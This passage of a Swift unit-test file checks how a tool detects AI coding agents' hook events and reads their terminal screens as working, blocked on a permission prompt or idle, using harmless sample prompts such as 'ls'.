    func testGrokCopyOfTheClaudeHooksIsDropped() {
        let event: [String: Any] = ["hook_event_name": "Stop", "hookEventName": "stop", "sessionId": "g"]
        let agent = AgentHooks.identify(label: .claude, event: event)
        XCTAssertTrue(AgentHooks.isClaudeHookCopy(label: .claude, agent: agent))
        XCTAssertFalse(AgentHooks.isClaudeHookCopy(label: .grok, agent: .grok))
        XCTAssertFalse(AgentHooks.isClaudeHookCopy(label: .claude, agent: .cursor))
    }

    // MARK: What the screens say

    private func detect(_ agent: AgentKind, _ lines: [String]) -> ScreenDetection? {
        ScreenDetector.detect(lines: lines, rules: ScreenDetector.builtIn.rules(for: agent))
    }

    func testGeminiScreens() {
        XCTAssertEqual(detect(.gemini, ["⠏ Thinking... (esc to cancel, 12s)"])?.state, .working)
        let question = detect(.gemini, ["Allow execution of: 'ls'?", "● 1. Allow once", "  2. Allow for this session",
                                        "  3. No, suggest changes (esc)"])
        XCTAssertEqual(question?.state, .blocked)
        XCTAssertTrue(question?.visibleBlocker ?? false)
        let idle = detect(.gemini, [">   Type your message or @path/to/file"])
        XCTAssertTrue(idle?.idlePrompt ?? false)
    }

    func testCursorQuestionIsSeenOnTheScreen() {
        let question = detect(.cursor, ["Run this command?", "  ls -la", "→ Run (once) (y)", "  Reject & propose changes (p)"])
        XCTAssertTrue(question?.visibleBlocker ?? false)
        XCTAssertEqual(detect(.cursor, ["Generating", "ctrl+c to stop"])?.state, .working)
        XCTAssertTrue(detect(.cursor, ["→ Add a follow-up"])?.idlePrompt ?? false)
    }

    func testAnAgentWithoutRulesReadsNothing() {
        XCTAssertTrue(ScreenDetector.builtIn.rules(for: .kimi).isEmpty)
        XCTAssertTrue(ScreenDetector.builtIn.rules(for: .none).isEmpty)
    }
}
